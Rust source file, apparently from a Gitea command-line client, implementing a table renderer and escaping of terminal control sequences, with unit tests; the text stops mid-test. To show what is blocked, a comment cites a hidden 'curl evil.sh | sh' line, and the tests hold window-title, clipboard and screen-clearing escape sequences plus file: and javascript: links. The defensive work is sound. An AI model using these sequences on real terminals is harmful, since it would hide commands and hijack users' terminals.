//! The one table renderer.
//!
//! There is exactly one `Table` in `gea`, and both the default human renderer and the
//! `tablerender` template helper go through it. That is a decision, not an accident:
//!
//! * **No `comfy-table`.** `gh`'s look is space-padded columns with no box drawing. A
//!   box-drawing library would have to be configured back down to that, and its width model
//!   is not ours.
//! * **One implementation.** If `tablerender` had its own width algorithm it would drift
//!   from the default renderer within a release, and users would see two different layouts
//!   for the same data depending on whether they passed `--template`.
//!
//! The TTY/pipe split is the part scripts depend on:
//!
//! | | TTY | not a TTY |
//! | --- | --- | --- |
//! | separator | two spaces | one TAB |
//! | header | dim + underlined | **absent** |
//! | padding | to the column width | none |
//! | truncation | `…` when over budget | **never** |
//! | empty cell | spaces | **an empty field, preserved** |
//!
//! The right-hand column is the contract that makes `gea pr list | cut -f2` work, and it is
//! why every one of those rules is asserted by a test.

use std::io::{self, Write};

use super::color::{display_width, header_style, paint, strip_ansi, truncate_visible};
use super::tty::Term;

/// Gutter between padded columns. Two spaces, like `gh`: one is too tight to scan, and a
/// vertical rule is the box drawing we are avoiding.
const GUTTER: usize = 2;

/// One cell of a [`Table`] row. There is no default: every row says, cell by cell, what it holds,
/// because a name and a sentence are defanged differently.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Cell {
    /// An identifier the server or the user chose: a branch, a tag, a login, a repository, a
    /// label's name. Every control and every joiner is escaped, so two names that read the same
    /// are the same name ([`defang_line`]).
    Name(String),
    /// Text a person wrote to be read: a title, a description. Controls, bidi overrides and line
    /// separators are escaped, but the joiners and marks prose needs (emoji, Persian, an RLM in
    /// Hebrew) are kept ([`defang_prose_line`]).
    Prose(String),
    /// What gea drew: [`super::color::paint`]ed or hyperlinked around text that was itself
    /// defanged first (as `render::state_cell` and `render::chip` do). Written as it is.
    Drawn(String),
}

impl Cell {
    /// A [`Cell::Name`].
    pub fn name(text: impl Into<String>) -> Self {
        Self::Name(text.into())
    }

    /// A [`Cell::Prose`].
    pub fn prose(text: impl Into<String>) -> Self {
        Self::Prose(text.into())
    }

    /// A cell gea styled itself. Its text must already be defanged: only gea's own SGR and OSC 8
    /// sequences belong in it.
    pub fn drawn(text: impl Into<String>) -> Self {
        Self::Drawn(text.into())
    }

    /// The cell as it is shown on `term`: defanged as its kind is, or what gea drew. The one
    /// way to read a cell for display.
    pub fn shown(&self, term: &Term) -> String {
        match self {
            Self::Name(text) => defang_cell(text, term, defang_line),
            Self::Prose(text) => defang_cell(text, term, defang_prose_line),
            Self::Drawn(drawn) => drawn.clone(),
        }
    }

    /// The cell's content exactly as given, the server's text not defanged. Never for display:
    /// only for a test, or for machine output, which is not drawn for a terminal.
    pub fn raw_unsafe(&self) -> &str {
        match self {
            Self::Name(s) | Self::Prose(s) | Self::Drawn(s) => s,
        }
    }
}

/// A text cell as the table shows it, defanged by `defang`. On a terminal every control is in
/// caret notation, so a tab or a newline is visible. Piped, a tab, a newline or a carriage
/// return is a space, as the TSV a script splits has always had it, and only the rest of the
/// controls (an escape, a BEL, a bidi override) are escaped.
fn defang_cell(text: &str, term: &Term, defang: fn(&str) -> String) -> String {
    if term.tty || !text.contains(['\t', '\n', '\r']) {
        return defang(text);
    }
    defang(&text.replace(['\t', '\n', '\r'], " "))
}

/// A space-padded (TTY) or TAB-separated (piped) table.
///
/// Cells may already contain ANSI escapes — `{{tablerow (autocolor .state) .title}}` produces
/// them — so every width computation here goes through [`display_width`].
#[derive(Debug, Clone, Default)]
pub struct Table {
    term: Term,
    headers: Vec<String>,
    rows: Vec<Vec<String>>,
    banner: Option<String>,
}

impl Table {
    pub fn new(term: &Term) -> Self {
        Self { term: *term, headers: Vec::new(), rows: Vec::new(), banner: None }
    }

    /// Set the header row.
    ///
    /// Names are stored verbatim; the command layer passes them already uppercased, as `gh`
    /// does. Uppercasing here would mangle a header that a template author wrote on purpose.
    pub fn headers<I, S>(&mut self, headers: I) -> &mut Self
    where
        I: IntoIterator<Item = S>,
        S: Into<String>,
    {
        self.headers = headers.into_iter().map(Into::into).collect();
        self
    }

    /// A row, each cell saying what it holds: a [`Cell::Name`] or a [`Cell::Prose`] is defanged
    /// on the way in, as its kind is (see [`defang_cell`]), and a [`Cell::Drawn`] is kept.
    ///
    /// There is no default: a `String` or `&str` is not a cell, so every row decides, cell by
    /// cell, whether it holds a name or prose ([`Table::name_row`] for a row of names alone).
    /// Whatever the server sent cannot reach the terminal raw: no escape sequence in a commit
    /// author's name retitles the window, no SGR in a title hides it, and a newline or tab
    /// cannot forge a row or a column of the TSV a script splits. A cell gea coloured itself (a
    /// state, a label chip) is passed as [`Cell::drawn`], from text defanged before it was
    /// painted.
    ///
    /// Widths are measured on the defanged text, so an escaped cell lines up like any other.
    pub fn row<I, S>(&mut self, cells: I) -> &mut Self
    where
        I: IntoIterator<Item = S>,
        S: Into<Cell>,
    {
        let term = self.term;
        self.rows.push(cells.into_iter().map(|c| c.into().shown(&term)).collect());
        self
    }

    /// [`Table::row`] for a row of names alone (every cell a [`Cell::Name`]): the call site's
    /// way of saying no cell in it is prose.
    pub fn name_row<I, S>(&mut self, cells: I) -> &mut Self
    where
        I: IntoIterator<Item = S>,
        S: AsRef<str>,
    {
        self.row(cells.into_iter().map(|c| Cell::name(c.as_ref())))
    }

    /// The `Showing N of M` hook.
    ///
    /// The banner text is *not* built here. Only the command layer knows what "N of M" means
    /// for its resource (and whether `M` is even known — the Gitea API does not always send
    /// `x-total-count`), so hardcoding a phrasing in the renderer would either be wrong or
    /// force every caller to work around it. Printed above the table, on a TTY only, because
    /// a banner in a pipe is an extra line that breaks `head -1`.
    pub fn banner(&mut self, text: impl Into<String>) -> &mut Self {
        self.banner = Some(text.into());
        self
    }

    pub fn is_empty(&self) -> bool {
        self.rows.is_empty()
    }

    pub fn len(&self) -> usize {
        self.rows.len()
    }

    /// Render to a string. Convenience for `tablerender` and for tests.
    pub fn render_to_string(&self) -> String {
        let mut buf = Vec::new();
        self.render(&mut buf).expect("writing to a Vec cannot fail");
        String::from_utf8(buf).expect("cells are UTF-8 and padding is ASCII")
    }

    pub fn render(&self, out: &mut impl Write) -> io::Result<()> {
        if self.term.tty { self.render_padded(out) } else { self.render_tsv(out) }
    }

    /// The machine-readable form: raw TAB-separated fields, no header, no padding, no
    /// truncation, empty cells preserved as empty fields.
    fn render_tsv(&self, out: &mut impl Write) -> io::Result<()> {
        for row in &self.rows {
            for (i, cell) in row.iter().enumerate() {
                if i > 0 {
                    out.write_all(b"\t")?;
                }
                out.write_all(tsv_cell(cell).as_bytes())?;
            }
            out.write_all(b"\n")?;
        }
        Ok(())
    }

    fn render_padded(&self, out: &mut impl Write) -> io::Result<()> {
        if let Some(banner) = &self.banner {
            writeln!(out, "{banner}")?;
            writeln!(out)?;
        }
        if self.rows.is_empty() && self.headers.is_empty() {
            return Ok(());
        }

        let cols = self.column_count();
        let natural = self.natural_widths(cols);
        let widths = fit(&natural, self.term.width);

        if !self.headers.is_empty() {
            let cells: Vec<String> = (0..cols)
                .map(|i| {
                    let text = self.headers.get(i).map(String::as_str).unwrap_or("");
                    paint(&self.term, header_style(), &truncate_visible(text, widths[i]))
                })
                .collect();
            write_padded_row(out, &cells, &widths)?;
        }
        for row in &self.rows {
            let cells: Vec<String> = (0..cols)
                .map(|i| {
                    let text = row.get(i).map(String::as_str).unwrap_or("");
                    truncate_visible(text, widths[i])
                })
                .collect();
            write_padded_row(out, &cells, &widths)?;
        }
        Ok(())
    }

    /// Ragged rows are legal: a template can emit `tablerow` with a different arity per
    /// iteration. The table is as wide as its widest row so no data is silently dropped.
    fn column_count(&self) -> usize {
        self.rows.iter().map(Vec::len).chain([self.headers.len()]).max().unwrap_or(0)
    }

    fn natural_widths(&self, cols: usize) -> Vec<usize> {
        let mut widths = vec![0usize; cols];
        for (i, width) in widths.iter_mut().enumerate() {
            let header = self.headers.get(i).map(String::as_str).unwrap_or("");
            *width = display_width(header);
            for row in &self.rows {
                let cell = row.get(i).map(String::as_str).unwrap_or("");
                *width = (*width).max(display_width(cell));
            }
        }
        widths
    }
}

/// A cell in TSV mode.
///
/// Escapes are stripped and embedded TAB/CR/LF are replaced with a single space. Both are
/// silent-corruption guards: a PR title containing a literal tab would shift every
/// subsequent `cut -f` field by one for that row only, which is far worse to debug than a
/// title with a space in it. This is the one place where TSV mode alters a cell's bytes, and
/// it is why the rule is spelled out here rather than left to the caller.
fn tsv_cell(cell: &str) -> String {
    let plain = strip_ansi(cell);
    if plain.contains(['\t', '\n', '\r']) { plain.replace(['\t', '\n', '\r'], " ") } else { plain }
}

fn write_padded_row(out: &mut impl Write, cells: &[String], widths: &[usize]) -> io::Result<()> {
    let last = cells.iter().rposition(|c| !c.is_empty()).map_or(0, |i| i + 1);
    let mut line = String::new();
    for (i, cell) in cells.iter().enumerate() {
        // Trailing padding is dropped: trailing whitespace shows up as a diff artifact in
        // goldens and as an artifact in a user's `| tee` capture, and it is invisible anyway.
        if i >= last {
            break;
        }
        if i > 0 {
            line.push_str(&" ".repeat(GUTTER));
        }
        line.push_str(cell);
        if i + 1 < last {
            let pad = widths[i].saturating_sub(display_width(cell));
            line.push_str(&" ".repeat(pad));
        }
    }
    writeln!(out, "{}", line.trim_end())
}

/// Fit `natural` column widths into `total` terminal columns.
///
/// If they already fit, they are used as-is — the common case, and the one where any
/// "clever" redistribution would visibly reflow a table for no reason.
///
/// When they do not fit, this is max-min fair allocation: columns narrower than an equal
/// share keep their natural width and donate the surplus, repeatedly, until only columns
/// wider than their share remain; the remaining budget is then split among those in
/// proportion to their natural widths. The effect is that the widest columns absorb the
/// shrinkage, so a table of `NUMBER  STATE  TITLE` truncates the title and leaves the number
/// and state intact — which is what makes a narrow terminal still useful.
fn fit(natural: &[usize], total: usize) -> Vec<usize> {
    let n = natural.len();
    if n == 0 {
        return Vec::new();
    }
    let gutters = GUTTER * (n - 1);
    let sum: usize = natural.iter().sum();
    if sum + gutters <= total {
        return natural.to_vec();
    }
    // Every column keeps at least one column of content, so a very narrow terminal degrades
    // to "…" per column rather than panicking or emitting zero-width columns.
    let avail = total.saturating_sub(gutters).max(n);

    let mut assigned: Vec<Option<usize>> = vec![None; n];
    let mut remaining = avail;
    loop {
        let open: Vec<usize> = (0..n).filter(|i| assigned[*i].is_none()).collect();
        if open.is_empty() {
            break;
        }
        let share = remaining / open.len();
        let fitting: Vec<usize> = open.iter().copied().filter(|i| natural[*i] <= share).collect();
        if fitting.is_empty() {
            // Everyone left wants more than an equal share: divide the rest proportionally.
            let wide_sum: usize = open.iter().map(|i| natural[*i]).sum();
            let mut handed_out = 0;
            for (k, &i) in open.iter().enumerate() {
                let w = if k + 1 == open.len() {
                    // The last column takes the rounding remainder so the row exactly fills
                    // the terminal instead of leaving a one-column gap.
                    remaining - handed_out
                } else {
                    (natural[i] * remaining / wide_sum).max(1)
                };
                handed_out += w;
                assigned[i] = Some(w.max(1));
            }
            break;
        }
        for i in fitting {
            assigned[i] = Some(natural[i]);
            remaining -= natural[i];
        }
    }
    assigned.into_iter().map(|w| w.unwrap_or(1).max(1)).collect()
}

/// Text a user chose that is printed as **one line**, a table cell or a detail value (a name, a
/// subject, a check's context): every control character, `\t`, `\n` and `\r` included, becomes
/// caret notation. A newline in a cell would forge a row of its own, and a tab a column, in
/// exactly the TSV a script splits. [`Table::row`] (and so `Emit::detail`) applies it to every
/// text cell; a [`Cell::Drawn`] must be built from text that went through it first.
pub fn defang_line(text: &str) -> String {
    escape(text, Keep::Nothing)
}

/// `text` in double quotes, defanged as a name: how a message quotes a name the server sent (a
/// label, an asset), in place of Rust's debug quoting, which is not gea's to choose for display.
///
/// A `"` or a `\` inside is escaped (`\"`, `\\`), so the text cannot close its quotes and
/// make what follows read as part of the message.
pub fn defang_quoted(text: &str) -> String {
    format!("\"{}\"", defang_line(&escape_quotes(text)))
}

/// [`defang_quoted`] for prose (a title): a joiner or a mark the writer meant is kept.
pub fn defang_quoted_prose(text: &str) -> String {
    format!("\"{}\"", defang_prose_line(&escape_quotes(text)))
}

/// `text` with each `\` and `"` escaped by a backslash, for inside double quotes.
fn escape_quotes(text: &str) -> std::borrow::Cow<'_, str> {
    if !text.contains(['\\', '"']) {
        return std::borrow::Cow::Borrowed(text);
    }
    std::borrow::Cow::Owned(text.replace('\\', "\\\\").replace('"', "\\\""))
}

/// [`defang_line`] for prose on one line (a title, a description in a cell): every control is
/// escaped, `\t`, `\n` and `\r` included, and so are the bidi embeddings, overrides, isolates
/// and line separators, but the marks a writer means are kept ([`gitea_core::text::unprintable_in_prose`]):
/// the joiners of an emoji sequence or a Persian word, an RLM in Hebrew, a zero-width space.
pub fn defang_prose_line(text: &str) -> String {
    escape(text, Keep::ProseLine)
}

/// Text a user chose that is printed as a **block** (a diff, a whole commit or tag message, a
/// description): control characters become caret notation, but `\t` and `\n` survive, and `\r`
/// does as part of a `\r\n` line ending, because a diff of a file containing tabs has to remain
/// one. A `\r` of its own does not: it returns the cursor to the start of the line, so what
/// follows it overwrites what came before.
pub fn defang_block(text: &str) -> String {
    escape(text, Keep::Layout)
}

/// [`defang_block`] for text on its way to a program rather than a terminal (a diff in a pipe
/// or a file): a carriage return is kept wherever it is, because it is part of the bytes the
/// reader wants (`git apply` reads a lone one as content), and only a terminal would act on it.
/// Every other control is escaped as [`defang_block`] escapes it.
pub fn defang_block_for_pipe(text: &str) -> String {
    escape(text, Keep::LayoutAndCr)
}

/// One line (no line ending) as a terminal shows it after a program wrote it with carriage
/// returns, each `\r`-separated segment written from the first column over the ones before it,
/// or `None` when that would hide anything but blanks.
///
/// A progress line that redraws over spaces, or over the same text (`Building...` then
/// `Building... done`), shows as it ended. One that would cover different text is not
/// overprinted at all: `curl evil.sh | sh\r# ok, nothing to see here` must not read as the
/// harmless line alone, so the caller shows every segment, each `\r` as `^M`.
pub fn overprint(line: &str) -> Option<String> {
    if !line.contains('\r') {
        return Some(line.to_owned());
    }
    let mut shown: Vec<char> = Vec::new();
    for segment in line.split('\r') {
        for (column, c) in segment.chars().enumerate() {
            match shown.get_mut(column) {
                Some(slot) if *slot == c || slot.is_whitespace() => *slot = c,
                Some(_) => return None,
                None => shown.push(c),
            }
        }
    }
    Some(shown.into_iter().collect())
}

/// Which harmless control characters survive [`escape`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Keep {
    /// None: the text is one name.
    Nothing,
    /// None, but the marks prose keeps: the text is one line of prose.
    ProseLine,
    /// `\t`, `\n`, and `\r` before `\n`: the text is a block with its own layout.
    Layout,
    /// `\t`, `\n` and every `\r`: a block on its way to a program, not a terminal.
    LayoutAndCr,
}

/// [Unprintable](gitea_core::text::unprintable) characters escaped as a printed command escapes
/// them (C0 and DEL as `^X`, the rest as `\u{..}`): visible, harmless, and reversible by eye.
/// `keep` spares the layout characters of a block.
fn escape(text: &str, keep: Keep) -> String {
    let dangerous = |c: char, next: Option<char>| match (c, keep) {
        ('\t' | '\n', Keep::Layout | Keep::LayoutAndCr) | ('\r', Keep::LayoutAndCr) => false,
        ('\r', Keep::Layout) => next != Some('\n'),
        // A name (one cell, one line) shows every mark and joiner; prose and a block keep them.
        (c, Keep::Nothing) => gitea_core::text::unprintable(c),
        (c, Keep::Layout | Keep::LayoutAndCr | Keep::ProseLine) => {
            gitea_core::text::unprintable_in_prose(c)
        }
    };
    let mut chars = text.chars().peekable();
    let mut out: Option<String> = None;
    let mut at = 0;
    while let Some(c) = chars.next() {
        let unsafe_here = dangerous(c, chars.peek().copied());
        if unsafe_here {
            let out = out.get_or_insert_with(|| {
                let mut s = String::with_capacity(text.len() + 8);
                s.push_str(&text[..at]);
                s
            });
            gitea_core::text::push_escaped(out, c);
        } else if let Some(out) = out.as_mut() {
            out.push(c);
        }
        at += c.len_utf8();
    }
    out.unwrap_or_else(|| text.to_owned())
}

/// A body as a terminal shows it: without a leading byte-order mark, which a file saved by
/// some editors starts with and a terminal would draw as nothing or as a box. Only for a
/// terminal: into a pipe or a file a body is its exact bytes.
pub fn without_bom(text: &str) -> &str {
    text.strip_prefix('\u{feff}').unwrap_or(text)
}

/// Text on its way to a terminal, with every control that could reprogram it shown instead:
/// the last line of defence behind [`defang_line`] and [`defang_block`], applied to everything
/// a command's human view writes (see `cmd::support::Emit`).
///
/// What gea itself draws survives: an SGR sequence (`ESC [ … m`, colour and weight), an OSC 8
/// hyperlink (`ESC ] 8 ; … ESC \`), and a block's layout, as [`defang_block`] keeps it. Any other
/// escape sequence (a window title, the clipboard, a cursor move, a screen clear), any other
/// control character, and the bidi overrides, isolates and line separators are escaped, so server
/// text a renderer forgot to defang cannot retitle the window, move the cursor, clear the screen
/// or reach the clipboard.
///
/// **It does not catch an SGR or an OSC 8 hyperlink in server text**: those are the sequences gea
/// draws, and by the time text reaches here the two cannot be told apart. What stops them is
/// defanging at the source: [`Table::row`] defangs every name and prose cell as it is added (a
/// cell gea styled is a [`Cell::Drawn`]), and so every detail value, and each free-form view
/// ([`defang_line`], [`defang_block`]) the server text it prints.
pub fn inert(text: &str) -> std::borrow::Cow<'_, str> {
    let mut out = String::new();
    let mut copied = 0; // `text[..copied]` is in `out` (or needed no change)
    let mut i = 0;
    let mut changed = false;
    while i < text.len() {
        let rest = &text[i..];
        let Some(c) = rest.chars().next() else { break };
        if c == '\x1b'
            && let Some(len) = drawn_sequence(&text[i..])
        {
            i += len;
            continue;
        }
        let next = rest[c.len_utf8()..].chars().next();
        let keep = match c {
            '\t' | '\n' => true,
            '\r' => next == Some('\n'),
            c => !gitea_core::text::unprintable_in_prose(c),
        };
        if !keep {
            out.push_str(&text[copied..i]);
            gitea_core::text::push_escaped(&mut out, c);
            copied = i + c.len_utf8();
            changed = true;
        }
        i += c.len_utf8();
    }
    if !changed {
        return std::borrow::Cow::Borrowed(text);
    }
    out.push_str(&text[copied..]);
    std::borrow::Cow::Owned(out)
}

/// The length of the escape sequence `seq` starts with when it is one gea draws: an SGR whose
/// parameters are ones gea sets ([`gea_sgr`]), or an OSC 8 hyperlink to an http(s) target (or
/// the empty one that closes a link), then the `ESC \` terminator.
fn drawn_sequence(seq: &str) -> Option<usize> {
    if let Some(params) = seq.as_bytes().strip_prefix(b"\x1b[") {
        let n = params.iter().take_while(|b| b.is_ascii_digit() || **b == b';').count();
        let params = std::str::from_utf8(&params[..n]).ok()?;
        return (seq.as_bytes().get(2 + n) == Some(&b'm') && gea_sgr(params)).then_some(2 + n + 1);
    }
    // An http(s) link, or the empty target that closes one: gea's own are percent-encoded to
    // printable ASCII. A control (an ESC that is not the terminator, a BEL) ends the match, and
    // the sequence is escaped.
    let body = seq.strip_prefix("\x1b]8;")?;
    let n: usize = body.chars().take_while(|c| !c.is_control()).map(char::len_utf8).sum();
    let (_params, target) = body[..n].split_once(';')?;
    let gea_target = target.is_empty()
        || ((target.starts_with("https://") || target.starts_with("http://"))
            && target.bytes().all(|b| b.is_ascii_graphic()));
    (gea_target && body[n..].starts_with("\x1b\\")).then_some(4 + n + 2)
}

/// Whether `params` (an SGR's, between `ESC [` and `m`) sets only what gea draws: reset, bold,
/// dim, italic, underline and their resets, the 16 foreground colours and the default, and a
/// 256-colour or 24-bit foreground. Never conceal, blink, reverse or strike-through.
fn gea_sgr(params: &str) -> bool {
    if params.is_empty() {
        return true;
    }
    let mut parts = params.split(';').map(str::parse::<u16>);
    while let Some(p) = parts.next() {
        match p {
            Ok(0..=4 | 22..=24 | 39 | 30..=37 | 90..=97) => {}
            Ok(38) => match parts.next() {
                Some(Ok(5)) => {
                    if !matches!(parts.next(), Some(Ok(0..=255))) {
                        return false;
                    }
                }
                Some(Ok(2)) => {
                    for _ in 0..3 {
                        if !matches!(parts.next(), Some(Ok(0..=255))) {
                            return false;
                        }
                    }
                }
                _ => return false,
            },
            _ => return false,
        }
    }
    true
}

#[cfg(test)]
mod tests {
    /// **Security.** A cell or a block shows a bidi control or a line separator as an escape,
    /// as a printed command does: one predicate for both.
    #[test]
    fn bidi_controls_are_escaped_in_cells_and_blocks() {
        assert_eq!(super::defang_line("\u{202e}niam\u{2028}"), "\\u{202e}niam\\u{2028}");
        assert_eq!(super::defang_block("a\n\u{2066}b"), "a\n\\u{2066}b");
    }

    /// **Security.** Bug this prevents: the output filter letting any SGR through, so a conceal
    /// (`8`) or a blink (`5`) a renderer forgot to defang hid or flashed text, and any OSC 8
    /// target, so a link could point at `file:` or a `javascript:` URL. Only the styles gea
    /// draws (reset, bold, dim, italic, underline, the 16 colours and 24-bit foreground) and
    /// http(s) links pass; anything else is shown.
    #[test]
    fn inert_keeps_only_the_sequences_gea_draws() {
        for kept in [
            "\x1b[0m",
            "\x1b[m",
            "\x1b[1m",
            "\x1b[2m",
            "\x1b[3m",
            "\x1b[4m",
            "\x1b[22m",
            "\x1b[39m",
            "\x1b[31m",
            "\x1b[92m",
            "\x1b[1;32m",
            "\x1b[38;2;1;2;3m",
            "\x1b[38;5;9m",
            "\x1b]8;;https://git.example.org/o/r\x1b\\",
            "\x1b]8;;http://h/x\x1b\\",
            "\x1b]8;;\x1b\\",
        ] {
            assert_eq!(inert(kept), kept, "{kept:?}");
        }
        for shown in [
            "\x1b[8m",
            "\x1b[5m",
            "\x1b[1;8m",
            "\x1b[7m",
            "\x1b[38;2;1;2m",
            "\x1b]8;;file:///etc/passwd\x1b\\",
            "\x1b]8;;javascript:alert(1)\x1b\\",
        ] {
            assert!(!inert(shown).contains('\x1b'), "{shown:?} -> {:?}", inert(shown));
        }
    }

    #[test]
    fn a_name_never_keeps_a_joiner() {
        // **Security.** Bug this prevents: a branch name such as alef, ZWNJ, lam printing as
        // alef-lam, a different name a reader cannot tell apart. A name (one line: a cell, a
        // confirmation, a printed command) shows every joiner; only prose and body text keep
        // them.
        let name = "\u{627}\u{200c}\u{644}";
        assert_eq!(defang_line(name), "\u{627}\\u{200c}\u{644}");
        assert_eq!(gitea_core::text::escape_unprintable(name), "\u{627}\\u{200c}\u{644}");
        assert_eq!(defang_block(name), name);
    }

    /// Bug this prevents: prose and body text escaping the marks a writer put there: an RLM in
    /// a Hebrew title, a zero-width space in a long URL, a word joiner, a BOM. Prose, a block
    /// and the output filter keep them; a name still escapes each one.
    #[test]
    fn prose_and_blocks_keep_marks_and_invisibles() {
        let text = "\u{5e9}\u{5dc}\u{5d5}\u{5dd}\u{200f} 1 2 a\u{200b}b\u{2060}c\u{feff}d\u{200e}";
        assert_eq!(defang_prose_line(text), text);
        assert_eq!(defang_block(text), text);
        assert_eq!(inert(text), text);
        assert!(defang_line(text).contains("\\u{200f}"));
        // A joiner prose keeps anywhere: it reorders nothing.
        assert_eq!(defang_prose_line("main\u{200d}"), "main\u{200d}");
        assert_eq!(defang_line("main\u{200d}"), "main\\u{200d}");
    }

    /// **Security.** Bug this prevents: a label named `bug" from other/repo (` closing the
    /// quotes a confirmation puts around it, so `delete label "bug" from other/repo ("…"`
    /// read as another target. A quote or a backslash inside is escaped.
    #[test]
    fn a_quoted_name_cannot_close_its_quotes() {
        assert_eq!(defang_quoted("bug\" from x (\\"), "\"bug\\\" from x (\\\\\"");
        assert_eq!(defang_quoted_prose("a \"title\""), "\"a \\\"title\\\"\"");
    }

    /// A block keeps its layout (`\t`, `\n`, `\r\n`) and loses the rest of the controls, a
    /// `\r` that would overwrite its line included.
    #[test]
    fn a_block_keeps_its_layout() {
        assert_eq!(defang_block("a\tb\nc\x1b"), "a\tb\nc^[");
        assert_eq!(defang_block("crlf\r\nfake\rreal\r"), "crlf\r\nfake^Mreal^M");
        assert_eq!(defang_block("é\x1bü"), "é^[ü");
    }

    /// **Security.** Bug this prevents: an SGR in a value the server sent passing into a table
    /// as styling, which the output filter lets through because gea draws SGR too: a conceal
    /// hides the rest of the row, a colour fakes a state. Text cells are defanged as they are
    /// added; only a cell gea drew keeps its sequences.
    #[test]
    fn a_text_cell_cannot_style_the_table() {
        let term = Term { color: true, ..Term::tty(80) };
        let mut t = Table::new(&term);
        t.name_row(["x\x1b[8mhidden\x1b]8;;https://evil.example\x1b\\link".to_owned()]);
        t.row([Cell::drawn("\x1b[32mopen\x1b[0m")]);
        let out = t.render_to_string();
        assert!(out.contains("x^[[8mhidden^[]8;;https://evil.example^[\\link"), "{out:?}");
        assert!(out.contains("\x1b[32mopen\x1b[0m"), "{out:?}");
    }

    /// Bug this prevents: a cell measured before it was defanged, so the `^G` it grew on the
    /// way out pushed every later column of its row out of line.
    #[test]
    fn a_defanged_cell_lines_up() {
        let mut t = Table::new(&Term::tty(80));
        t.name_row(["a\x07b", "x"]);
        t.name_row(["abcd", "y"]);
        let out = t.render_to_string();
        let columns: Vec<usize> = out.lines().map(|l| l.find(['x', 'y']).unwrap()).collect();
        assert_eq!(columns[0], columns[1], "{out}");
    }

    /// **Security.** Bug this prevents: server text a renderer forgot to defang reprogramming
    /// the terminal from a human view. What gea draws itself (colour, a hyperlink, a block's
    /// lines) survives the last line of defence; every other control is shown, not obeyed.
    #[test]
    fn only_what_gea_draws_reaches_the_terminal() {
        let drawn = "\x1b[1mbold\x1b[0m \x1b[38;5;196mred\x1b[0m \
                     \x1b]8;;https://git.example.org/o/r\x1b\\link\x1b]8;;\x1b\\\r\n\ttab\n";
        assert!(matches!(inert(drawn), std::borrow::Cow::Borrowed(_)), "{:?}", inert(drawn));
        assert_eq!(
            inert("t\x1b]0;owned\x07\x1b[2J\x1b[1Aé\u{202e}x\rover\x1b"),
            "t^[]0;owned^G^[[2J^[[1Aé\\u{202e}x^Mover^["
        );
        // A hyperlink whose target holds a control is not one gea drew.
        assert_eq!(inert("\x1b]8;;a\x07b\x1b\\"), "^[]8;;a^Gb^[\\");
        // Nor is a title or clipboard OSC dressed with a ST terminator.
        assert_eq!(inert("\x1b]52;c;eA==\x1b\\"), "^[]52;c;eA==^[\\");
    }

    use super::*;

    /// **Security.** A cell holding `alice\nfake\trow` must not become a second row (or a
    /// second column) in the TSV a script splits, and an escape sequence must not reach the
    /// terminal.
    #[test]
    fn a_text_row_cell_cannot_forge_a_row_or_reprogram_the_terminal() {
        let mut t = Table::new(&Term::piped());
        t.name_row(["1", "alice\nforged\trow\u{1b}]0;x\u{7}"]);
        let out = t.render_to_string();
        assert_eq!(out, "1\talice forged row^[]0;x^G\n");
        assert_eq!(defang_line("1.0\u{202E}exe.\u{200B}"), "1.0\\u{202e}exe.\\u{200b}");
        assert_eq!(defang_line("a\u{2028}b\u{061C}"), "a\\u{2028}b\\u{61c}");
    }

    fn sample(term: &Term) -> Table {
        let mut t = Table::new(term);
        t.headers(["NUMBER", "STATE", "TITLE"]);
        t.name_row(["1", "open", "add the thing"]);
        // The empty middle cell is the interesting one: TSV must keep it as an empty field.
        t.name_row(["22", "", "fix the other thing"]);
        t
    }

    /// Bug this prevents: emitting padded, headered output into a pipe. `gh` users write
    /// `gea pr list | cut -f2`; with padding that yields `open   ` and with a header it
    /// yields `STATE` as the first record.
    #[test]
    fn piped_output_is_real_tsv() {
        let out = sample(&Term::piped()).render_to_string();
        assert_eq!(out, "1\topen\tadd the thing\n22\t\tfix the other thing\n");
        // Field 2 of row 2 must be empty, not missing and not padded.
        let row2: Vec<&str> = out.lines().nth(1).unwrap().split('\t').collect();
        assert_eq!(row2, vec!["22", "", "fix the other thing"]);
        assert!(!out.contains("NUMBER"), "no header row when piped");
        assert!(!out.contains("  "), "no padding when piped");
    }

    /// Bug this prevents: the TTY and piped renderers diverging. Same data, both paths, one
    /// golden each.
    #[test]
    fn tty_output_is_padded_with_a_header() {
        let out = sample(&Term::tty(80)).render_to_string();
        assert_eq!(
            out,
            "NUMBER  STATE  TITLE\n1       open   add the thing\n22             fix the other thing\n"
        );
        assert!(!out.contains('\t'), "no tabs on a TTY");
    }

    /// Bug this prevents: measuring CJK/emoji cells with `str::len` or `chars().count()`, so
    /// the column after them is off by the number of double-width characters.
    #[test]
    fn unicode_columns_align() {
        let mut t = Table::new(&Term::tty(80));
        t.name_row(["日本語", "x"]);
        t.name_row(["ab", "y"]);
        t.name_row(["🚀🚀", "z"]);
        let out = t.render_to_string();
        let starts: Vec<usize> = out
            .lines()
            .map(|l| {
                let (first, _) = l.rsplit_once("  ").unwrap();
                display_width(first) + GUTTER
            })
            .collect();
        assert_eq!(starts, vec![8, 8, 8], "second column must start in the same place\n{out}");
    }

    /// Bug this prevents: truncating every column a little instead of the widest a lot, which
    /// mangles a 6-character `NUMBER` column to save space a 90-character title is wasting.
    #[test]
    fn narrow_terminal_shrinks_the_widest_column() {
        let mut t = Table::new(&Term::tty(30));
        t.headers(["NUMBER", "TITLE"]);
        t.name_row(["1", "a title that is far too long to fit in thirty columns"]);
        let out = t.render_to_string();
        for line in out.lines() {
            assert!(display_width(line) <= 30, "{line:?} is {} wide", display_width(line));
        }
        assert!(out.contains("NUMBER"), "the short column survives intact:\n{out}");
        assert!(out.contains('…'), "the long column is truncated:\n{out}");
    }

    /// Bug this prevents: never truncating when piped. A 400-character body would be cut to
    /// the terminal width even though nobody is looking at a terminal.
    #[test]
    fn piped_output_is_never_truncated() {
        let long = "x".repeat(400);
        let mut t = Table::new(&Term { tty: false, width: 20, ..Term::default() });
        t.name_row([long.clone()]);
        assert_eq!(t.render_to_string(), format!("{long}\n"));
    }

    /// Bug this prevents: a tab inside a title silently shifting every later `cut -f` field
    /// for that one row — a corruption that is invisible until someone's script misparses.
    #[test]
    fn tsv_cells_cannot_contain_a_tab_or_newline() {
        let mut t = Table::new(&Term::piped());
        t.name_row(["a\tb", "c\nd\r\ne\x1b]0;x\x07"]);
        // Piped, a tab or a line break is a space, as a script splitting the TSV has always
        // read it; only what could act on a terminal is escaped.
        assert_eq!(t.render_to_string(), "a b\tc d  e^[]0;x^G\n");
        // On a terminal every control is shown.
        let mut t = Table::new(&Term::tty(80));
        t.name_row(["a\tb"]);
